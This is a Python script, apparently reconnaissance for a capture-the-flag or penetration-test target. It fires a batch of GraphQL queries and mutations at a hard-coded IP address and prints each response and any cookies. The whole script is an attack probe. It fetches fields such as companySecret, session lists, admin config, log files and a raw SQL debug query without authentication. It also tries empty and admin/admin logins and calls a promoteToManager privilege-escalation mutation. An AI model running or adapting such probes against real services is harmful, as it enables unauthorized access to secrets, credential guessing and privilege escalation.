import json, urllib.request, urllib.error
URL="http://34.14.161.157:8083/graphql"
def gql(q, variables=None, headers=None):
    h={"Content-Type":"application/json","User-Agent":"curl/8"}
    if headers: h.update(headers)
    data=json.dumps({"query":q,"variables":variables or {}}).encode()
    r=urllib.request.Request(URL,data=data,method="POST",headers=h)
    try:
        with urllib.request.urlopen(r,timeout=20) as resp:
            return resp.status, resp.read().decode("utf-8","replace"), dict(resp.headers)
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8","replace"), dict(e.headers)
qs = {
 "me":"{ me }",
 "serverTime":"{ serverTime }",
 "systemVersion":"{ systemVersion }",
 "companySecret":"{ companySecret }",
 "listActiveSessions":"{ listActiveSessions(filter: \"\") }",
 "adminPanelConfig":"{ adminPanelConfig(token: \"\") }",
 "internalLogViewer":"{ internalLogViewer(date: \"2026-01-01\", file: \"access.log\") }",
 "debugSqlQuery":"{ debugSqlQuery(query: \"SELECT 1\") }",
 "legacyLogin_empty":'mutation { legacyLogin(username:"", password:"") { token } }',
 "legacyLogin_admin":'mutation { legacyLogin(username:"admin", password:"admin") { token } }',
 "promote":"mutation { promoteToManager { newRole } }",
 "updateMetadata":'mutation { updateMetadata(metadataJson:"{}") { ok } }',
}
for k,q in qs.items():
    s,b,h=gql(q)
    print("=====",k,"->",s, b[:500])
    sc=h.get("Set-Cookie")
    if sc: print("   set-cookie:", sc[:120])
